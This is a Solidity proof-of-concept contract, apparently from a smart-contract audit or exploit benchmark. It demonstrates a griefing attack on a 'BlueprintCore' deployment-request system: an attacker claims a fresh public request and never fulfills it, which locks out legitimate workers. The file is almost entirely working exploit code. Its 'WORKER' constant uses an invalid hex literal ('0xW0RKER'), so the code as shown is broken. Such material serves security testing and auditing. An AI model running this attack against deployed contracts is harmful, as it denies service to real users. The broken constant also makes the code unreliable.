// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_108_L00_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xW0RKER);
    address internal constant USER = address(0xBEEF01);

    function _mkRequest(bytes32 pid, string memory prop)
        internal
        returns (bytes32 reqId)
    {
        vm.prank(USER);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77ACC);
        _attacker(attacker);

        // Two fresh, unassigned public deployment requests.
        bytes32 pidA = keccak256("project-A");
        bytes32 pidB = keccak256("project-B");
        bytes32 reqA = _mkRequest(pidA, "proposal-A");
        bytes32 reqB = _mkRequest(pidB, "proposal-B");

        // Baseline: legitimate worker claims reqA successfully.
        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "baseline claim should succeed");

        // Attack: malicious worker claims the fresh reqB and never fulfills it.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // After attack: legitimate worker can no longer claim fresh reqB.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "fresh request should be blocked after attacker claim");
    }
}
